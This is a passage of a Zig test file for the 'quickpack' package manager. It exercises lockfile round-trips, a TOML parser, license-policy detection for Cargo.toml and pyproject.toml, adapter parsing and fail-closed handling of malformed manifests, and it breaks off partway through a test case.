    try std.testing.expectError(error.InvalidLockfile, manifest.Lockfile.decodeForReader(alloc, "version: 4\nresolution: null\npackages: {}\n"));
    try std.testing.expectError(error.InvalidAdapter, adapter.AdapterOverlay.parseFromYaml(alloc, "schema: 2\nkind: cmake\n"));
}

test "qsyaml: lockfile golden key parity (v1, v2 & v3) and N1 null/absent/value contract" {
    const alloc = std.testing.allocator;
    const h1 = "1111111111111111111111111111111111111111111111111111111111111111";
    const h2 = "2222222222222222222222222222222222222222222222222222222222222222";
    const h3 = "3333333333333333333333333333333333333333333333333333333333333333";
    const h4 = "4444444444444444444444444444444444444444444444444444444444444444";
    const h5 = "5555555555555555555555555555555555555555555555555555555555555555";
    const commit = "0123456789abcdef0123456789abcdef01234567";

    var lf = manifest.Lockfile.init(alloc);
    defer lf.deinit();
    {
        var sec: manifest.LockSection = .{
            .key = try alloc.dupe(u8, "metal/macos/arm64"),
            .backend = try alloc.dupe(u8, "metal"),
            .os = try alloc.dupe(u8, "macos"),
            .arch = try alloc.dupe(u8, "arm64"),
            .build_mode = .build,
            .resolution = h1.*,
        };
        errdefer sec.deinit(alloc);
        try sec.provided_backends.append(alloc, try alloc.dupe(u8, "metal"));

        var entry: manifest.LockEntry = .{
            .name = try alloc.dupe(u8, "fullpkg"),
            .kind = .kernel,
            .source = .github,
            .resolved = try alloc.dupe(u8, "git+https://github.com/org/repo.git"),
            .subdir = try alloc.dupe(u8, "sub/dir"),
            .base_identity_sha256 = try alloc.dupe(u8, manifest.BASE_INPUTS_PREFIX ++ h4),
            .commit = try alloc.dupe(u8, commit),
            .adapter = try alloc.dupe(u8, "cmake"),
            .limits = .{ .entries = 100, .bytes = 1024 * 1024 },
            .sha256 = try alloc.dupe(u8, "sha256-tree-v2:" ++ h2),
            .source_sha256 = try alloc.dupe(u8, "sha256-tree-v2:" ++ h3),
            .prepared_sha256 = try alloc.dupe(u8, "sha256-tree-v2:" ++ h2),
            .tag = try alloc.dupe(u8, "fullpkg-v1.2.3"),
            .archive_name = try alloc.dupe(u8, "fullpkg-1.2.3-source.tar.gz"),
            .archive_kind = .source,
            .archive_sha256 = try alloc.dupe(u8, h4),
            .built = true,
        };
        try entry.patches.append(alloc, .{
            .path = try alloc.dupe(u8, "patches/fix.patch"),
            .sha256 = try alloc.dupe(u8, h4),
        });
        try entry.addEdge(alloc, .{
            .from = try alloc.dupe(u8, "root:app"),
            .want = try alloc.dupe(u8, "^1.2.0"),
            .tag = try alloc.dupe(u8, "v1.2.3"),
            .request_sha256 = h5.*,
        });
        try sec.entries.append(alloc, entry);
        try lf.upsertSection(sec);
    }

    // Serialize v4 lock and verify emitted key sets == accepted decoder key sets.
    const v4_bytes = try lf.serialize(alloc);
    defer alloc.free(v4_bytes);

    var doc = try qsyaml.parse(alloc, v4_bytes, .{ .max_bytes = manifest.lock_max_bytes });
    defer doc.deinit();
    const root_map = try doc.asMap(null);
    try root_map.expectOnly(&manifest.LOCK_V4_ROOT_KEYS, null);
    try std.testing.expectEqual(manifest.LOCK_V4_ROOT_KEYS.len, root_map.entries.count());

    const secs_map = try root_map.getMap("sections", null);
    const sec_map = try secs_map.getMap("metal/macos/arm64", null);
    try sec_map.expectOnly(&manifest.LOCK_V5_SECTION_KEYS, null);
    try std.testing.expectEqual(manifest.LOCK_V5_SECTION_KEYS.len, sec_map.entries.count());

    const pkgs_map = try sec_map.getMap("packages", null);
    const ent_map = try pkgs_map.getMap("fullpkg", null);
    try ent_map.expectOnly(&manifest.LOCK_V5_ENTRY_KEYS, null);
    try std.testing.expectEqual(manifest.LOCK_V5_ENTRY_KEYS.len, ent_map.entries.count());

    const patches_list = try ent_map.getList("patches", null);
    try std.testing.expectEqual(@as(usize, 1), patches_list.len);
    const patch_map = try patches_list[0].asMap("patches", null);
    try patch_map.expectOnly(&manifest.LOCK_PATCH_KEYS, null);
    try std.testing.expectEqual(manifest.LOCK_PATCH_KEYS.len, patch_map.entries.count());

    const edges_list = try ent_map.getList("edges", null);
    try std.testing.expectEqual(@as(usize, 1), edges_list.len);
    const edge_map = try edges_list[0].asMap("edges", null);
    try edge_map.expectOnly(&manifest.LOCK_EDGE_KEYS, null);
    try std.testing.expectEqual(manifest.LOCK_EDGE_KEYS.len, edge_map.entries.count());

    // Round-trip through Lockfile.decodeForReader must be byte-identical.
    var parsed_v4 = try manifest.Lockfile.decodeForReader(alloc, v4_bytes);
    defer parsed_v4.deinit();
    const re_v4 = try parsed_v4.serialize(alloc);
    defer alloc.free(re_v4);
    try std.testing.expectEqualStrings(v4_bytes, re_v4);

    // v1 lock golden check: exact v1 root key set accepted, marked legacy.
    const v1_text = "version: 1\npackages:\n  a:\n    kind: libs\n    source: path\n    resolved: path:a\n    install_path: .quickpack/libs/a\n    sha256: \"sha256-tree-v2:" ++ h2 ++ "\"\n";
    var v1_doc = try qsyaml.parse(alloc, v1_text, .{ .max_bytes = manifest.lock_max_bytes });
    defer v1_doc.deinit();
    const v1_root = try v1_doc.asMap(null);
    try v1_root.expectOnly(&manifest.LOCK_V1_ROOT_KEYS, null);
    var parsed_v1 = try manifest.Lockfile.decodeForReader(alloc, v1_text);
    defer parsed_v1.deinit();
    try std.testing.expectEqual(@as(?u8, 1), parsed_v1.legacy_version);

    // N1 null/absent/unknown-key refusals.
    const bad_locks = [_][]const u8{
        "version: 3\npackages: {}\n",
        "version: 3\nresolution: null\npackages: {}\nextra: 1\n",
        "version: 2\npackages: {}\n",
        "version: 2\nresolution: null\npackages: {}\nextra: 1\n",
        "version: 1\nresolution: null\npackages: {}\n",
        v1_text ++ "    unknown_entry_key: foo\n",
        v1_text ++ "    source_sha256: null\n",
        v1_text ++ "    prepared_sha256: null\n",
        v1_text ++ "    identity_sha256: null\n",
        v1_text ++ "    request_sha256: null\n",
        v1_text ++ "    commit: null\n",
        v1_text ++ "    patches:\n      - path: p.patch\n        sha256: " ++ h4 ++ "\n        extra: 1\n",
    };
    for (bad_locks) |bad| {
        try std.testing.expectError(error.InvalidLockfile, manifest.Lockfile.decodeForReader(alloc, bad));
    }
    try std.testing.expectError(error.InvalidSubdir, manifest.Lockfile.decodeForReader(alloc, v1_text ++ "    subdir: null\n"));
}

fn repoRootPrefix(io: std.Io) []const u8 {
    if (std.Io.Dir.cwd().statFile(io, "bindings/python/pyproject.toml", .{})) |_| {
        return "";
    } else |_| {}
    if (std.Io.Dir.cwd().statFile(io, "../../bindings/python/pyproject.toml", .{})) |_| {
        return "../../";
    } else |_| {}
    return "";
}

test "short names: every table row has the name and kind that its package declares (#1891)" {
    const alloc = std.testing.allocator;
    const io = std.testing.io;
    for (short_names_mod.TABLE) |entry| {
        const full = try std.fmt.allocPrint(alloc, "{s}{s}/quickpack.yaml", .{ repoRootPrefix(io), entry.subdir });
        defer alloc.free(full);
        const txt = try std.Io.Dir.cwd().readFileAlloc(io, full, alloc, .limited(manifest.manifest_max_bytes));
        defer alloc.free(txt);
        var m = try manifest.Manifest.parseFromYaml(alloc, txt);
        defer m.deinit();
        try std.testing.expectEqualStrings(entry.package_name, m.name);
        try std.testing.expectEqual(@as(?manifest.DepKind, entry.kind), m.package_kind);
    }
}

test "qsyaml: all shipped manifests, recipes, adapters, and locks decode cleanly" {
    const alloc = std.testing.allocator;
    const io = std.testing.io;
    const root_prefix = repoRootPrefix(io);

    const shipped_manifests = [_][]const u8{
        "quickpack.yaml",
        "packages/quickpack/quickpack.yaml",
        "packages/quickdevice/quickpack.yaml",
        "packages/quickengine/quickpack.yaml",
        "packages/quickbatch/quickpack.yaml",
        "packages/quickquant/quickpack.yaml",
        "packages/quickstream/quickpack.yaml",
        "packages/quickgroup-common/quickpack.yaml",
        "packages/backends/quickcuda/quickpack.yaml",
        "packages/backends/quickhip/quickpack.yaml",
        "packages/backends/quickrdna4/quickpack.yaml",
        "adapters/pinned-example.yaml",
    };
    for (shipped_manifests) |p| {
        const full = try std.fmt.allocPrint(alloc, "{s}{s}", .{ root_prefix, p });
        defer alloc.free(full);
        const txt = try std.Io.Dir.cwd().readFileAlloc(io, full, alloc, .limited(manifest.manifest_max_bytes));
        defer alloc.free(txt);
        var m = try manifest.Manifest.parseFromYaml(alloc, txt);
        defer m.deinit();
        try std.testing.expect(m.name.len > 0);
    }

    {
        const full = try std.fmt.allocPrint(alloc, "{s}adapters/mlx-serve-primitives.yaml", .{root_prefix});
        defer alloc.free(full);
        const txt = try std.Io.Dir.cwd().readFileAlloc(io, full, alloc, .limited(adapter.adapter_max_bytes));
        defer alloc.free(txt);
        var ov = try adapter.AdapterOverlay.parseFromYaml(alloc, txt);
        defer ov.deinit(alloc);
        try std.testing.expectEqualStrings("raw_asset", ov.kind.?);
    }
}

test "toml (#453): single owner parser handles sections, arrays, inline tables, escapes, and refuses invalid/unsupported forms" {
    const alloc = std.testing.allocator;

    const sample =
        \\# Cargo-like TOML fixture
        \\[package]
        \\name = "demo-crate"
        \\version.workspace = true
        \\license = 'MIT OR Apache-2.0'
        \\note = "line1\n\"quoted\" \u0041"
        \\
        \\[workspace.package]
        \\version = "1.2.3"
        \\license = "Apache-2.0"
        \\
        \\[lib]
        \\name = "demo_lib"
        \\crate-type = [
        \\  "cdylib", # trailing comment
        \\  "staticlib",
        \\]
        \\
        \\[[bin]]
        \\name = "tool-a"
        \\
        \\[[bin]]
        \\name = "tool-b"
        \\
        \\[dependencies]
        \\serde = { version = "1.0", features = ["derive"] }
        \\opt = 3
        \\flag = true
        \\ts = 2026-12-18 05:00:00Z
        \\
    ;
    var doc = try toml.parse(alloc, sample, .{});
    defer doc.deinit();

    try std.testing.expectEqualStrings("demo-crate", doc.stringField("package", "name").?);
    try std.testing.expectEqualStrings("MIT OR Apache-2.0", doc.stringField("package", "license").?);
    try std.testing.expectEqualStrings("line1\n\"quoted\" A", doc.stringField("package", "note").?);
    try std.testing.expectEqualStrings("1.2.3", doc.stringField("workspace.package", "version").?);
    try std.testing.expectEqualStrings("demo_lib", doc.stringField("lib", "name").?);
    const vtbl = doc.field("package", "version").?.table;
    try std.testing.expectEqual(true, vtbl.getBool("workspace").?);
    const ct = doc.field("lib", "crate-type").?.array.items.items;
    try std.testing.expectEqual(@as(usize, 2), ct.len);
    try std.testing.expectEqualStrings("cdylib", ct[0].string);
    try std.testing.expectEqualStrings("staticlib", ct[1].string);

    // Refused forms: multi-line strings, duplicate key, table redefinition after dotted key,
    // extending inline table, bare unquoted identifier, inline trailing comma, size & depth caps.
    try std.testing.expectError(toml.Error.UnsupportedToml, toml.parse(alloc, "[package]\nlicense = \"\"\"MIT\"\"\"\n", .{}));
    try std.testing.expectError(toml.Error.UnsupportedToml, toml.parse(alloc, "[package]\nlicense = '''MIT'''\n", .{}));
    try std.testing.expectError(toml.Error.DuplicateKey, toml.parse(alloc, "[package]\nname = \"a\"\nname = \"b\"\n", .{}));
    try std.testing.expectError(toml.Error.DuplicateTable, toml.parse(alloc, "[package]\nname = \"a\"\n[package]\nversion = \"1\"\n", .{}));
    try std.testing.expectError(toml.Error.DuplicateTable, toml.parse(alloc, "package.license = \"MIT\"\n[package]\nname = \"d\"\n", .{}));
    try std.testing.expectError(toml.Error.DuplicateTable, toml.parse(alloc, "[dependencies]\na = { v = \"1\" }\na.extra = true\n", .{}));
    try std.testing.expectError(toml.Error.InvalidToml, toml.parse(alloc, "[package]\nlicense = MIT\n", .{}));
    try std.testing.expectError(toml.Error.InvalidToml, toml.parse(alloc, "[project]\nlicense = { text = \"MIT\", }\n", .{}));
    try std.testing.expectError(toml.Error.InvalidToml, toml.parse(alloc, "[package]\nname = \"bad\x00nul\"\n", .{}));
    // Malformed arrays with heap-owning items must return InvalidToml with zero leaks/double-frees (#492).
    try std.testing.expectError(toml.Error.InvalidToml, toml.parse(alloc, "a = [\"x\"\n", .{}));
    try std.testing.expectError(toml.Error.InvalidToml, toml.parse(alloc, "a = [\"x\"\n \"y\"]\n", .{}));
    try std.testing.expectError(toml.Error.InvalidToml, toml.parse(alloc, "a = [{x=\"y\"}\n", .{}));
    try std.testing.expectError(toml.Error.InvalidToml, toml.parse(alloc, "a = [[\"x\", [\"y\"]\n", .{}));
    try std.testing.expectError(toml.Error.MaxBytesExceeded, toml.parse(alloc, "[package]\nname = \"too-big\"\n", .{ .max_bytes = 8 }));

    var deep: std.ArrayListUnmanaged(u8) = .empty;
    defer deep.deinit(alloc);
    try deep.appendSlice(alloc, "a = ");
    for (0..34) |_| try deep.append(alloc, '[');
    for (0..34) |_| try deep.append(alloc, ']');
    try deep.append(alloc, '\n');
    try std.testing.expectError(toml.Error.MaxDepthExceeded, toml.parse(alloc, deep.items, .{}));
}

test "license (#453): Cargo.toml workspace inheritance, pyproject.toml, and malformed TOML fail closed" {
    const alloc = std.testing.allocator;
    const io = std.testing.io;
    const mit_text = "MIT License\nPermission is hereby granted, free of charge, without restriction.\n";
    const gpl_text = "GNU GENERAL PUBLIC LICENSE\nVersion 3, 29 June 2007\n";

    var tmp = std.testing.tmpDir(.{});
    defer tmp.cleanup();
    const root = try std.fmt.allocPrint(alloc, ".zig-cache/tmp/{s}", .{&tmp.sub_path});
    defer alloc.free(root);

    const Case = struct {
        dir: []const u8,
        file: []const u8,
        text: []const u8,
        extra_file: ?[]const u8 = null,
        extra_data: ?[]const u8 = null,
        want_blocked: bool,
        want_spdx: ?[]const u8 = null,
    };

    const cases = [_]Case{
        // Plain Cargo.toml
        .{
            .dir = "c_plain",
            .file = "Cargo.toml",
            .text = "[package]\nname = \"d\"\nlicense = \"MIT\"\n",
            .want_blocked = false,
            .want_spdx = "MIT",
        },
        // Workspace inheritance resolving to GPL-3.0-or-later MUST block even alongside MIT LICENSE
        .{
            .dir = "c_ws_gpl_with_mit",
            .file = "Cargo.toml",
            .text = "[package]\nname = \"d\"\nlicense.workspace = true\n\n[workspace.package]\nlicense = \"GPL-3.0-or-later\"\n",
            .extra_file = "LICENSE",
            .extra_data = mit_text,
            .want_blocked = true,
            .want_spdx = "GPL-3.0-or-later",
        },
        // Workspace inheritance via inline table `{ workspace = true }`
        .{
            .dir = "c_ws_inline_gpl",
            .file = "Cargo.toml",
            .text = "[package]\nname = \"d\"\nlicense = { workspace = true }\n\n[workspace.package]\nlicense = \"GPL-3.0-or-later\"\n",
            .want_blocked = true,
            .want_spdx = "GPL-3.0-or-later",
        },
        // Workspace inheritance resolving to MIT passes default policy
        .{
            .dir = "c_ws_mit",
            .file = "Cargo.toml",
            .text = "[package]\nname = \"d\"\nlicense.workspace = true\n\n[workspace.package]\nlicense = \"MIT\"\n",
            .want_blocked = false,
            .want_spdx = "MIT",
        },
        // Unresolved `license.workspace = true` (no [workspace.package]) fails closed even with MIT LICENSE
        .{
            .dir = "c_ws_missing",
            .file = "Cargo.toml",
            .text = "[package]\nname = \"d\"\nlicense.workspace = true\n",
            .extra_file = "LICENSE",
            .extra_data = mit_text,
            .want_blocked = true,
            .want_spdx = "UNKNOWN",
        },
        // Workspace-root Cargo.toml with only `[workspace.package] license = "GPL-3.0-or-later"`
        .{
            .dir = "c_ws_root_only",
            .file = "Cargo.toml",
            .text = "[workspace.package]\nlicense = \"GPL-3.0-or-later\"\n",
            .extra_file = "LICENSE",
            .extra_data = mit_text,
            .want_blocked = true,
            .want_spdx = "GPL-3.0-or-later",
        },
        // Cargo.toml unsupported inline table `{ text = "MIT" }` fails closed
        .{
            .dir = "c_inline_text",
            .file = "Cargo.toml",
            .text = "[package]\nname = \"d\"\nlicense = { text = \"MIT\" }\n",
            .extra_file = "LICENSE",
            .extra_data = mit_text,
            .want_blocked = true,
            .want_spdx = "UNKNOWN",
        },
        // Cargo.toml inline table with both `file` and `text` fails closed
        .{
            .dir = "c_inline_both",
            .file = "Cargo.toml",
            .text = "[package]\nname = \"d\"\nlicense = { file = \"LICENSE\", text = \"GPL-3.0-or-later\" }\n",
            .extra_file = "LICENSE",
            .extra_data = mit_text,
            .want_blocked = true,
            .want_spdx = "UNKNOWN",
        },
        // Multi-line string `"""MIT"""` refused fail-closed even alongside MIT LICENSE
        .{
            .dir = "c_multiline",
            .file = "Cargo.toml",
            .text = "[package]\nname = \"d\"\nlicense = \"\"\"MIT\"\"\"\n",
            .extra_file = "LICENSE",
            .extra_data = mit_text,
            .want_blocked = true,
            .want_spdx = "UNKNOWN",
        },
        // Dotted `package.license = "MIT"` followed by `[package]` fails closed (TOML 1.0 DuplicateTable)
        .{
            .dir = "c_dotted_redef",
            .file = "Cargo.toml",
            .text = "package.license = \"MIT\"\n[package]\nname = \"d\"\n",
            .extra_file = "LICENSE",
            .extra_data = mit_text,
            .want_blocked = true,
            .want_spdx = "UNKNOWN",
        },
        // Standalone dotted `package.license = "GPL-3.0-or-later"` without `[package]` is caught and blocked
        .{
            .dir = "c_dotted_gpl",
            .file = "Cargo.toml",
            .text = "package.license = \"GPL-3.0-or-later\"\n",
            .extra_file = "LICENSE",
            .extra_data = mit_text,
            .want_blocked = true,
            .want_spdx = "GPL-3.0-or-later",
        },
        // `[lib]` section has no Cargo license field; MIT LICENSE governs
        .{
            .dir = "c_lib_only",
            .file = "Cargo.toml",
            .text = "[lib]\nlicense = \"GPL-3.0-or-later\"\n",
            .extra_file = "LICENSE",
            .extra_data = mit_text,
            .want_blocked = false,
            .want_spdx = "MIT",
        },
        // pyproject.toml PEP 639 string GPL
        .{
            .dir = "py_str_gpl",
            .file = "pyproject.toml",
            .text = "[project]\nname = \"d\"\nlicense = \"GPL-3.0-or-later\"\n",
            .want_blocked = true,
            .want_spdx = "GPL-3.0-or-later",
        },
        // pyproject.toml PEP 621 `{ text = "MIT" }`
        .{
            .dir = "py_text_mit",
            .file = "pyproject.toml",
            .text = "[project]\nname = \"d\"\nlicense = { text = \"MIT\" }\n",
            .want_blocked = false,
            .want_spdx = "MIT",
        },
        // pyproject.toml PEP 621 `{ file = "licenses/gpl.txt" }` pointing to nested GPL file
        // (outside top-level LICENSE*/COPYING* scan, proving `{ file = ... }` is resolved).
        .{
            .dir = "py_file_gpl",
            .file = "pyproject.toml",
            .text = "[project]\nname = \"d\"\nlicense = { file = \"licenses/gpl.txt\" }\n",
            .extra_file = "licenses/gpl.txt",
            .extra_data = gpl_text,
            .want_blocked = true,
            .want_spdx = "GPL-3.0",
        },
        // pyproject.toml PEP 621 `{ file = "../escape" }` fails closed
        .{
            .dir = "py_file_escape",
            .file = "pyproject.toml",
            .text = "[project]\nname = \"d\"\nlicense = { file = \"../escape\" }\n",
            .extra_file = "LICENSE",
            .extra_data = mit_text,
            .want_blocked = true,
            .want_spdx = "UNKNOWN",
        },
        // pyproject.toml invalid `{ file = "LICENSE", text = "MIT" }` fails closed
        .{
            .dir = "py_both_file_text",
            .file = "pyproject.toml",
            .text = "[project]\nname = \"d\"\nlicense = { file = \"LICENSE\", text = \"MIT\" }\n",
            .extra_file = "LICENSE",
            .extra_data = mit_text,
            .want_blocked = true,
            .want_spdx = "UNKNOWN",
        },
    };

    for (cases) |c| {
        try tmp.dir.createDirPath(io, c.dir);
        const fsub = try std.fmt.allocPrint(alloc, "{s}/{s}", .{ c.dir, c.file });
        defer alloc.free(fsub);
        try tmp.dir.writeFile(io, .{ .sub_path = fsub, .data = c.text });
        if (c.extra_file) |ef| {
            const esub = try std.fmt.allocPrint(alloc, "{s}/{s}", .{ c.dir, ef });
            defer alloc.free(esub);
            if (std.fs.path.dirname(esub)) |parent_dir| {
                try tmp.dir.createDirPath(io, parent_dir);
            }
            try tmp.dir.writeFile(io, .{ .sub_path = esub, .data = c.extra_data.? });
        }
        const pkg_path = try std.fmt.allocPrint(alloc, "{s}/{s}", .{ root, c.dir });
        defer alloc.free(pkg_path);
        var h = try store_mod.Dir.openPath(alloc, pkg_path);
        defer h.close();
        var rep = try license.checkPackageLicense(alloc, io, &h, true, null);
        defer rep.deinit();
        try std.testing.expectEqual(c.want_blocked, rep.blocked);
        if (c.want_spdx) |want| {
            var found = false;
            for (rep.findings.items) |f| {
                if (std.mem.eql(u8, f.spdx, want)) found = true;
            }
            if (!found and std.mem.eql(u8, want, "UNKNOWN") and rep.refused.items.len > 0) {
                found = true;
            }
            try std.testing.expect(found);
        }
    }

    // Explicit deny policy applies to workspace-inherited MIT license.
    {
        const pkg_path = try std.fmt.allocPrint(alloc, "{s}/c_ws_mit", .{root});
        defer alloc.free(pkg_path);
        var h = try store_mod.Dir.openPath(alloc, pkg_path);
        defer h.close();
        var pol: license.LicensePolicy = .{};
        defer pol.deinit(alloc);
        try pol.deny.append(alloc, try alloc.dupe(u8, "MIT"));
        var rep = try license.checkPackageLicense(alloc, io, &h, true, &pol);
        defer rep.deinit();
        try std.testing.expect(rep.blocked);
        try std.testing.expectEqualStrings("MIT", rep.block_spdx.?);
    }

    // Workspace member whose `[workspace.package]` lives in a parent `Cargo.toml`
    // (`license.workspace = true` or `license-file.workspace = true` with MIT `LICENSE`):
    // records an UNKNOWN finding + warning (not a hard manifest error), so default policy
    // blocks with block_spdx=UNKNOWN while `allow_unknown: true` and `allow: ["*"]` + `deny: ["GPL-3.0-only"]` pass.
    for ([_][]const u8{
        "[package]\nname = \"d\"\nlicense.workspace = true\n",
        "[package]\nname = \"d\"\nlicense-file.workspace = true\n",
    }, 0..) |member_toml, idx| {
        const dir_name = try std.fmt.allocPrint(alloc, "cargo_member_only_{d}", .{idx});
        defer alloc.free(dir_name);
        try tmp.dir.createDirPath(io, dir_name);
        const csub = try std.fmt.allocPrint(alloc, "{s}/Cargo.toml", .{dir_name});
        defer alloc.free(csub);
        try tmp.dir.writeFile(io, .{ .sub_path = csub, .data = member_toml });
        const lsub = try std.fmt.allocPrint(alloc, "{s}/LICENSE", .{dir_name});
        defer alloc.free(lsub);
        try tmp.dir.writeFile(io, .{ .sub_path = lsub, .data = mit_text });
        const pkg_path = try std.fmt.allocPrint(alloc, "{s}/{s}", .{ root, dir_name });
        defer alloc.free(pkg_path);
        var h = try store_mod.Dir.openPath(alloc, pkg_path);
        defer h.close();

        // Default policy blocks with UNKNOWN + warning.
        var rep_def = try license.checkPackageLicense(alloc, io, &h, true, null);
        defer rep_def.deinit();
        try std.testing.expect(rep_def.blocked);
        try std.testing.expectEqualStrings("UNKNOWN", rep_def.block_spdx.?);
        try std.testing.expect(rep_def.warnings.items.len >= 1);

        // `allow_unknown: true` passes.
        const pol_unk: license.LicensePolicy = .{ .allow_unknown = true };
        var rep_unk = try license.checkPackageLicense(alloc, io, &h, true, &pol_unk);
        defer rep_unk.deinit();
        try std.testing.expect(!rep_unk.blocked);

        // `allow: ["*"]` with `deny: ["GPL-3.0-only"]` passes.
        var pol_wild_deny: license.LicensePolicy = .{};
        defer pol_wild_deny.deinit(alloc);
        try pol_wild_deny.allow.append(alloc, try alloc.dupe(u8, "*"));
        try pol_wild_deny.deny.append(alloc, try alloc.dupe(u8, "GPL-3.0-only"));
        var rep_wd = try license.checkPackageLicense(alloc, io, &h, true, &pol_wild_deny);
        defer rep_wd.deinit();
        try std.testing.expect(!rep_wd.blocked);
    }

    // Shipped `bindings/python/pyproject.toml` parses cleanly through the single TOML owner.
    {
        const py_dir = try std.fmt.allocPrint(alloc, "{s}bindings/python", .{repoRootPrefix(io)});
        defer alloc.free(py_dir);
        var h = try store_mod.Dir.openPath(alloc, py_dir);
        defer h.close();
        var rep = try license.checkPackageLicense(alloc, io, &h, true, null);
        defer rep.deinit();
        try std.testing.expect(!rep.blocked);
        try std.testing.expectEqualStrings("Apache-2.0", rep.primary_license.?);
    }
}

test "adapter (#453 + M18): exact crate-type parsing via toml.zig and std.zon build.zig.zon parsing" {
    const alloc = std.testing.allocator;

    // Exact crate-type elements (not substring matches in comments or unrelated names).
    {
        var meta = try adapter.parseCargoToml(alloc,
            \\[package]
            \\name = "sub-test"
            \\version.workspace = true
            \\[workspace.package]
            \\version = "0.9.1"
            \\[lib]
            \\crate-type = ["rlib", "not-cdylib", "my_staticlib"] # cdylib dylib staticlib
            \\
        );
        defer meta.deinit(alloc);
        try std.testing.expectEqualStrings("sub-test", meta.pkg_name.?);
        try std.testing.expectEqualStrings("0.9.1", meta.version.?);
        try std.testing.expect(!meta.has_cdylib);
        try std.testing.expect(!meta.has_dylib);
        try std.testing.expect(!meta.has_staticlib);
    }
    // Multi-line crate-type array with exact matches.
    {
        var meta = try adapter.parseCargoToml(alloc,
            \\[package]
            \\name = "multi-ct"
            \\version = "1.0.0"
            \\[lib]
            \\crate-type = [
            \\  "cdylib",
            \\  "dylib",
            \\]
            \\
        );
        defer meta.deinit(alloc);
        try std.testing.expect(meta.has_cdylib);
        try std.testing.expect(meta.has_dylib);
        try std.testing.expect(!meta.has_staticlib);
    }
    // Malformed / unsupported Cargo.toml fails closed with InvalidAdapter.
    try std.testing.expectError(error.InvalidAdapter, adapter.parseCargoToml(alloc, "[package]\nname = \"\"\"bad\"\"\"\n"));
    try std.testing.expectError(error.InvalidAdapter, adapter.parseCargoToml(alloc, "[lib]\ncrate-type = \"cdylib\"\n"));

    // M18: `parseZigZon` uses Zig's ZON parser — nested `.dependencies` fields do not leak into
    // top-level `.name`/`.version`, supports both `.enum_literal` and `"string"` `.name`, and
    // refuses malformed ZON.
    {
        var zm = try adapter.parseZigZon(alloc,
            \\.{
            \\    .dependencies = .{
            \\        .dep = .{
            \\            .name = .wrong_nested,
            \\            .version = "9.9.9",
            \\        },
            \\    },
            \\    .name = .real_pkg,
            \\    .version = "0.4.2",
            \\}
            \\
        );
        defer zm.deinit(alloc);
        try std.testing.expectEqualStrings("real_pkg", zm.name.?);
        try std.testing.expectEqualStrings("0.4.2", zm.version.?);
    }
    {
        var zm_str = try adapter.parseZigZon(alloc, ".{ .name = \"legacy_str\", .version = \"1.2.0\" }\n");
        defer zm_str.deinit(alloc);
        try std.testing.expectEqualStrings("legacy_str", zm_str.name.?);
        try std.testing.expectEqualStrings("1.2.0", zm_str.version.?);
    }
    {
        var zm_empty = try adapter.parseZigZon(alloc, ".{}\n");
        defer zm_empty.deinit(alloc);
        try std.testing.expect(zm_empty.name == null);
        try std.testing.expect(zm_empty.version == null);
    }
    try std.testing.expectError(error.InvalidAdapter, adapter.parseZigZon(alloc, ".{ .name = "));
}

test "license (#463): unparseable or oversized quickpack.yaml/.quickpack-adapted.yaml fails closed" {
    const alloc = std.testing.allocator;
    const io = std.testing.io;
    const mit_text = "MIT License\nPermission is hereby granted, free of charge, without restriction.\n";

    var tmp = std.testing.tmpDir(.{});
    defer tmp.cleanup();
    const root = try std.fmt.allocPrint(alloc, ".zig-cache/tmp/{s}", .{&tmp.sub_path});
    defer alloc.free(root);

    const runCase = struct {
        fn check(
            a: std.mem.Allocator,
            io_val: std.Io,
            td: *std.testing.TmpDir,
            root_path: []const u8,
            dir_name: []const u8,
            manifest_file: []const u8,
            manifest_bytes: []const u8,
            policy_opt: ?*const license.LicensePolicy,
        ) !license.LicenseReport {
            try td.dir.createDirPath(io_val, dir_name);
            const msub = try std.fmt.allocPrint(a, "{s}/{s}", .{ dir_name, manifest_file });
            defer a.free(msub);
            try td.dir.writeFile(io_val, .{ .sub_path = msub, .data = manifest_bytes });
            const lsub = try std.fmt.allocPrint(a, "{s}/LICENSE", .{dir_name});
            defer a.free(lsub);
            try td.dir.writeFile(io_val, .{ .sub_path = lsub, .data = mit_text });
            const pkg_path = try std.fmt.allocPrint(a, "{s}/{s}", .{ root_path, dir_name });
            defer a.free(pkg_path);
            var h = try store_mod.Dir.openPath(a, pkg_path);
            defer h.close();
            return license.checkPackageLicense(a, io_val, &h, true, policy_opt);
        }
    }.check;

    // 1. Valid GPL manifest + MIT LICENSE -> blocked on GPL-3.0-only.
    {
        var rep = try runCase(alloc, io, &tmp, root, "m_valid_gpl", "quickpack.yaml", "package:\n  name: p\n  license: GPL-3.0-only\n", null);
        defer rep.deinit();
        try std.testing.expect(rep.blocked);
        try std.testing.expectEqualStrings("GPL-3.0-only", rep.block_spdx.?);
    }

    // 2. Invalid YAML (tab + unterminated flow) + MIT LICENSE -> MUST block on quickpack.yaml.
    {
        var rep = try runCase(alloc, io, &tmp, root, "m_bad_indent", "quickpack.yaml", "package:\n  name: p\n  license: GPL-3.0-only\n\tbad: [unterminated\n", null);
        defer rep.deinit();
        try std.testing.expect(rep.blocked);
        try std.testing.expect(std.mem.endsWith(u8, rep.block_path.?, "/quickpack.yaml"));
    }

    // 3. Second doc marker + invalid YAML + MIT LICENSE -> MUST block.
    {
        var rep = try runCase(alloc, io, &tmp, root, "m_second_doc", "quickpack.yaml", "package:\n  name: p\n  license: GPL-3.0-only\n---\n: : :\n", null);
        defer rep.deinit();
        try std.testing.expect(rep.blocked);
        try std.testing.expect(std.mem.endsWith(u8, rep.block_path.?, "/quickpack.yaml"));
    }

    // 4. Unterminated string + MIT LICENSE -> MUST block.
    {
        var rep = try runCase(alloc, io, &tmp, root, "m_unterm_str", "quickpack.yaml", "package:\n  name: p\n  license: GPL-3.0-only\n  bad: \"unterminated\n", null);
        defer rep.deinit();
        try std.testing.expect(rep.blocked);
        try std.testing.expect(std.mem.endsWith(u8, rep.block_path.?, "/quickpack.yaml"));
    }

    // 5. Valid >256 KiB manifest (300 KiB comment padding before `license: GPL-3.0-only`) ->
    //    read in full (4 MiB cap), detects GPL-3.0-only, blocks!
    {
        var big: std.ArrayListUnmanaged(u8) = .empty;
        defer big.deinit(alloc);
        try big.appendSlice(alloc, "package:\n  name: p\n# ");
        try big.appendNTimes(alloc, 'x', 300 * 1024);
        try big.appendSlice(alloc, "\n  license: GPL-3.0-only\n");
        var rep = try runCase(alloc, io, &tmp, root, "m_over_256k", "quickpack.yaml", big.items, null);
        defer rep.deinit();
        try std.testing.expect(rep.blocked);
        try std.testing.expectEqualStrings("GPL-3.0-only", rep.block_spdx.?);
    }

    // 6. Oversized >4 MiB manifest + MIT LICENSE -> fails closed on TooLarge!
    {
